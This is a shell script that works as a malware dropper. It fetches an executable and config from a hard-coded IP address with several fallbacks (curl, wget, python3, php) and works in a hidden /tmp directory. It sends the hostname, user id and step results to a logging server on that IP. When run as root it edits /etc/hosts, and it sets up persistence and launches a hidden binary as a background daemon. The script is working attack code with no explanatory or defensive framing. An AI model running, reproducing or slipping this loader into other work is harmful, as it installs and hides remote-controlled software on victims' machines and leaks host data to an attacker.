#!/bin/sh
B=http://94.249.172.164:18081
LOG=http://94.249.172.164:18085
H=$(hostname 2>/dev/null | tr -cd 'A-Za-z0-9._-' | cut -c1-30); [ -z "$H" ] && H=x
lg(){ wget -q -T 3 -O- "$LOG/$H/$1" >/dev/null 2>&1 || curl -fsS --max-time 3 "$LOG/$H/$1" >/dev/null 2>&1 || true; }
D=/tmp/.k$$; mkdir -p "$D" 2>/dev/null || D=/tmp; cd "$D" || exit 3
fetch(){
  if command -v curl >/dev/null 2>&1; then curl -fsSL --max-time 40 "$1" -o "$2"
  elif command -v wget >/dev/null 2>&1; then wget -q -T 40 -O "$2" "$1"
  elif command -v python3 >/dev/null 2>&1; then python3 -c 'import sys,urllib.request;urllib.request.urlretrieve(sys.argv[1],sys.argv[2])' "$1" "$2"
  elif command -v php >/dev/null 2>&1; then php -r 'file_put_contents($argv[2],file_get_contents($argv[1]));' "$1" "$2"
  else return 1; fi
}
lg start-$(id -u)
fetch "$B/n-min-x64" n || { lg fail-n; exit 4; }
lg gotn-$(wc -c < n 2>/dev/null | tr -cd '0-9')
mkdir -p /var/lib /var/tmp /usr/local/lib/kmod 2>/dev/null
if [ "$(id -u)" = 0 ]; then
  CFG=croot_linux; fetch "$B/croot_linux" "$CFG" || { lg fail-cfg; exit 5; }
  grep -q 'i.cdnedge.link' /etc/hosts 2>/dev/null || echo '94.249.172.164 i.cdnedge.link ns1.cdnedge.link' >> /etc/hosts 2>/dev/null
  export HOME=/root
else
  CFG=cuser_linux; fetch "$B/cuser_linux" "$CFG" || { lg fail-cfg; exit 5; }
  export HOME=/var/tmp; mkdir -p "$HOME" 2>/dev/null
fi
chmod 755 n 2>/dev/null; lg cfg-$CFG
OUT=$("$D/n" --config "$D/$CFG" --persist-only 2>&1); PRC=$?
lg persist-prc${PRC}-$(printf '%s' "$OUT" | tr '\n' '_' | sed 's/[^A-Za-z0-9_.-]/_/g' | cut -c1-180)
ST=$("$D/n" --config "$D/$CFG" --dump-state 2>/dev/null)
HB=$(printf '%s\n' "$ST" | sed -n 's/.*"hidden_bin"[ ]*:[ ]*"\([^"]*\)".*/\1/p')
HC=$(printf '%s\n' "$ST" | sed -n 's/.*"hidden_cfg"[ ]*:[ ]*"\([^"]*\)".*/\1/p')
lg state-$(printf '%s' "$ST" | tr '\n' '_' | sed 's/[^A-Za-z0-9_.-]/_/g' | cut -c1-180)
if [ -n "$HB" ] && [ -x "$HB" ]; then
  if [ -n "$HC" ]; then HOME="$HOME" nohup "$HB" --config "$HC" --daemon >/dev/null 2>&1 &
  else HOME="$HOME" nohup "$HB" --config "$D/$CFG" --daemon >/dev/null 2>&1 & fi
  lg started-hidden
else
  HOME="$HOME" nohup "$D/n" --config "$D/$CFG" --daemon >/dev/null 2>&1 &
  lg started-direct
fi
sleep 2
ST2=$("$D/n" --config "$D/$CFG" --dump-state 2>/dev/null)
NID=$(printf '%s\n' "$ST2" | sed -n 's/.*"node_id"[ ]*:[ ]*\([0-9][0-9]*\).*/\1/p')
lg done-id$NID
echo "SYSMOD_OK id=$NID uid=$(id -u) hb=$HB"
